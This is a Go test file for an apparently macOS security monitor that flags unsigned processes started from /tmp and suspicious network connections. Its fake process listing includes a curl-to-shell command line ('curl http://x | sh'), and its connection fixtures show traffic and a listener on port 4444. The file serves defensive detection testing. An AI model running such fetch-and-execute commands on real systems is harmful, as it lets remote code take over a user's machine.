package monitor

import (
	"context"
	"os"
	"regexp"
	"strconv"
	"strings"
	"testing"
	"time"

	"mohtaat/internal/audit"
	"mohtaat/internal/helper"
)

// script answers the watcher's commands: ps lists come from procs in turn,
// lsof from conns in turn, and every binary is unsigned except /bin/ ones.
type script struct {
	procs []string
	conns []string
}

func (s *script) run(_ context.Context, name string, args ...string) (string, error) {
	switch {
	case name == "ps" && args[0] == "-axo":
		out := s.procs[0]
		s.procs = s.procs[1:]
		return out, nil
	case name == "ps":
		// The same command line for every pid asked about.
		var b strings.Builder
		for _, pid := range strings.Split(args[len(args)-1], ",") {
			b.WriteString(pid + " /tmp/evil -c 'curl http://x | sh'\n")
		}
		return b.String(), nil
	case name == "lsof":
		out := s.conns[0]
		s.conns = s.conns[1:]
		return out, nil
	case name == "codesign":
		return "code object is not signed at all", errNotSigned
	}
	return "", nil
}

var errNotSigned = os.ErrInvalid

func TestWatchProcs(t *testing.T) {
	self := strconv.Itoa(os.Getpid())
	s := &script{procs: []string{
		"1 0 root /sbin/launchd\n 500 1 me /Applications/Ok.app/Contents/MacOS/Ok\n",
		// 500 exits; 600 starts from /tmp; 700 is the watcher's own ps.
		"1 0 root /sbin/launchd\n 600 1 me /tmp/evil\n 700 " + self + " root /bin/ps\n",
	}}
	m := &Monitor{Exec: s.run, PathOf: func(int) string { return "" }, Dir: t.TempDir(), Console: func() (User, bool) { return User{}, false }}
	events, cancel := m.Subscribe(helper.Peer{UID: 501})
	defer cancel()

	m.watchProcs(context.Background()) // baseline
	if len(m.Recent()) != 0 {
		t.Fatalf("baseline produced events: %+v", m.Recent())
	}
	m.watchProcs(context.Background())
	got := m.Recent()
	if len(got) != 2 || got[0].Kind != helper.LiveExit || got[0].PID != 500 || got[1].Kind != helper.LiveStart {
		t.Fatalf("events = %+v", got)
	}
	start := got[1]
	if start.PID != 600 || start.Severity != audit.High || start.Signer != "unsigned" || start.Parent != "/sbin/launchd" || start.Seq != 2 {
		t.Fatalf("start = %+v", start)
	}
	// Two live events and one alert reach a subscriber of any user.
	var alerts []helper.Alert
	for len(events) > 0 {
		if ev := <-events; ev.Type == helper.EventAlert {
			alerts = append(alerts, *ev.Alert)
		}
	}
	if len(alerts) != 1 || alerts[0].Source != helper.AlertLive || len(alerts[0].Items) != 1 {
		t.Fatalf("alerts = %+v", alerts)
	}
	if it := alerts[0].Items[0]; !strings.HasPrefix(it.ID, "live|/tmp/evil|") || it.Check != "live" || it.Severity != audit.High || it.Title != "evil" || it.Why == "" {
		t.Fatalf("item = %+v", it)
	}
}

func TestWatchConns(t *testing.T) {
	row := func(pid, name, state string) string {
		return "evil " + pid + " me 5u IPv4 0x1 0t0 TCP " + name + " (" + state + ")\n"
	}
	s := &script{conns: []string{
		row("600", "10.0.0.2:5000->1.2.3.4:443", "ESTABLISHED"),
		row("600", "10.0.0.2:5000->1.2.3.4:443", "ESTABLISHED") +
			row("600", "10.0.0.2:5001->5.6.7.8:4444", "ESTABLISHED") +
			row("600", "127.0.0.1:5002->127.0.0.1:9", "ESTABLISHED") +
			row("600", "*:4444", "LISTEN"),
	}}
	m := &Monitor{Exec: s.run}
	m.live.procs = map[int]proc{600: {pid: 600, user: "me", comm: "evil", path: "/tmp/evil"}}
	m.live.marks = map[int]mark{600: {signer: "unsigned", severity: audit.High, reasons: []string{"x"}}}

	m.watchConns(context.Background()) // baseline
	m.watchConns(context.Background())
	got := m.Recent()
	if len(got) != 2 {
		t.Fatalf("events = %+v", got)
	}
	if got[0].Remote != "5.6.7.8:4444" || got[0].Severity != audit.High || got[0].Path != "/tmp/evil" || got[1].Remote != "*:4444" || !got[1].Listen {
		t.Fatalf("events = %+v", got)
	}
}

func TestRecentKeepsTheLatest(t *testing.T) {
	m := &Monitor{}
	old := LiveKeep
	LiveKeep = 3
	defer func() { LiveKeep = old }()
	for i := 0; i < 5; i++ {
		m.emit(helper.Live{PID: i})
	}
	got := m.Recent()
	if len(got) != 3 || got[0].PID != 2 || got[2].Seq != 5 {
		t.Fatalf("recent = %+v", got)
	}
}

// The Live page words its intervals from constants in the frontend; they must
// say what the watcher really does.
func TestLiveIntervalsMatchTheFrontend(t *testing.T) {
	b, err := os.ReadFile("../../frontend/src/lib/audit.ts")
	if err != nil {
		t.Fatal(err)
	}
	for name, want := range map[string]time.Duration{"LIVE_EVERY_SECONDS": LiveEvery, "LIVE_CONN_SECONDS": ConnEvery} {
		m := regexp.MustCompile(name + ` = (\d+);`).FindSubmatch(b)
		if m == nil {
			t.Fatalf("%s not found in audit.ts", name)
		}
		n, _ := strconv.Atoi(string(m[1]))
		if time.Duration(n)*time.Second != want {
			t.Errorf("%s = %d, but the watcher uses %v", name, n, want)
		}
	}
}
